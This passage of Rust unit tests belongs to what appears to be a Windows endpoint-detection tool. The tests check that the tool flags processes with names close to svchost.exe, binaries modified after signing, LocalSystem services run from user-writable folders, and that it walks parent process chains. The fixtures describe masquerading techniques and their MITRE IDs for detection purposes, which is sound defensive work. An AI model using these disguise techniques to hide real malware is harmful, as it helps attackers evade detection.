            proc(10, 4, "svchost.exe", good, "svchost.exe -k x"),
            proc(11, 4, "svchost.exe", bad, bad),
        ]);
        let f = correlate(&s, &Rules::builtin(), &files(&[good]));
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Alert);
    }

    #[test]
    fn lookalike_name_outside_system32_is_reported() {
        let bad = r"C:\ProgramData\svhcost.exe";
        let s = snap(vec![proc(10, 4, "svhcost.exe", bad, bad)]);
        let f = correlate(&s, &Rules::builtin(), &files(&[]));
        let hit = f
            .iter()
            .find(|f| f.message.starts_with("svhcost.exe"))
            .expect("finding");
        assert_ne!(hit.severity, Severity::Info);
        assert!(hit.mitre.contains(&"T1036.005".to_string()));
        let data = serde_json::to_string(&hit.data).unwrap();
        assert!(data.contains("imitates system process svchost.exe"));

        // Тот же файл в System32 — не подделка по имени
        let good = r"C:\Windows\System32\svhcost.exe";
        let s = snap(vec![proc(10, 4, "svhcost.exe", good, "svhcost.exe")]);
        let f = correlate(&s, &Rules::builtin(), &files(&[good]));
        assert!(!serde_json::to_string(&f).unwrap().contains("imitates"));
    }

    struct Tampered(&'static str);

    impl FileInspector for Tampered {
        fn signature(&self, path: &str) -> SignatureInfo {
            SignatureInfo {
                status: if path == self.0 {
                    smoky_core::snapshot::SIG_HASH_MISMATCH
                } else {
                    "NotSigned"
                }
                .into(),
                signer: String::new(),
                trusted: false,
                ..Default::default()
            }
        }
        fn sha256(&self, _path: &str) -> Option<String> {
            None
        }
    }

    #[test]
    fn tampered_signature_is_reported() {
        let exe = r"C:\Program Files\Vendor\app.exe";
        let s = snap(vec![proc(10, 4, "app.exe", exe, exe)]);
        let f = correlate(&s, &Rules::builtin(), &Tampered(exe));
        assert_eq!(f.len(), 1, "{f:?}");
        assert_ne!(f[0].severity, Severity::Info);
        assert!(f[0].mitre.contains(&"T1036.001".to_string()));
        let data = serde_json::to_string(&f[0].data).unwrap();
        assert!(data.contains("modified after signing"));
    }

    #[test]
    fn localsystem_service_outside_protected_dirs_is_suspicious() {
        let env = snap(vec![]).env;
        let svc = |path: &str, acct: &str| smoky_core::snapshot::ServiceInfo {
            path_name: path.into(),
            start_name: acct.into(),
            ..Default::default()
        };
        assert!(is_suspicious_service(
            &svc(r"C:\Users\Public\evil.exe", "LocalSystem"),
            &env
        ));
        assert!(is_suspicious_service(
            &svc(r"C:\Windows\Temp\e.exe -k", "LocalSystem"),
            &env
        ));
        assert!(!is_suspicious_service(
            &svc(r"C:\Windows\system32\svchost.exe -k netsvcs", "LocalSystem"),
            &env
        ));
        assert!(!is_suspicious_service(
            &svc(r"C:\Program Files\Vendor App\svc.exe /run", "LocalSystem"),
            &env
        ));
        assert!(is_suspicious_service(
            &svc(r"C:\Program Files\Vendor\svc.exe", r".\bob"),
            &env
        ));
    }

    #[test]
    fn process_chain_walks_parents_and_stops_on_loop() {
        let a = proc(2, 3, "a.exe", "a", "");
        let b = proc(3, 2, "b.exe", "b", "");
        let map: HashMap<u32, &ProcessInfo> = [(2, &a), (3, &b)].into_iter().collect();
        assert_eq!(process_chain(2, &map, 6), "a.exe(2) ← b.exe(3)");
    }
}
